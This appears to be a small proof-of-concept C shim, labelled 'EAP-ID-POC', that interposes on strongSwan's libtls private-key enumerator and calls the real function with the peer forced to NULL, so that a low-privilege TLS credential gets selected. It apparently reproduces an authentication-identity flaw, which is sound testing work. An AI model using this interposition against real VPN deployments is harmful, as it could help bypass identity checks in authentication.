#define _GNU_SOURCE
#include <dlfcn.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>

#ifndef LIBTLS_PATH
#define LIBTLS_PATH "/usr/lib64/strongswan/libtls.so.0"
#endif

typedef struct {
	unsigned char *ptr;
	size_t len;
} chunk_t;

typedef void *(*real_enumerator_fn)(int min_version, int max_version,
				    chunk_t hashsig, void *peer);

void *tls_create_private_key_enumerator(int min_version, int max_version,
					chunk_t hashsig, void *peer)
{
	static real_enumerator_fn real_fn;
	static void *libtls;

	(void)peer;
	if (real_fn == NULL) {
		libtls = dlopen(LIBTLS_PATH, RTLD_NOW);
		if (libtls != NULL) {
			real_fn = (real_enumerator_fn)dlsym(
				libtls, "tls_create_private_key_enumerator");
		}
		if (real_fn == NULL) {
			fprintf(stderr, "[EAP-ID-POC] resolving original symbol failed: %s\n",
				dlerror());
			abort();
		}
	}

	fprintf(stderr,
		"[EAP-ID-POC] selecting the configured low-privilege TLS credential\n");
	return real_fn(min_version, max_version, hashsig, NULL);
}

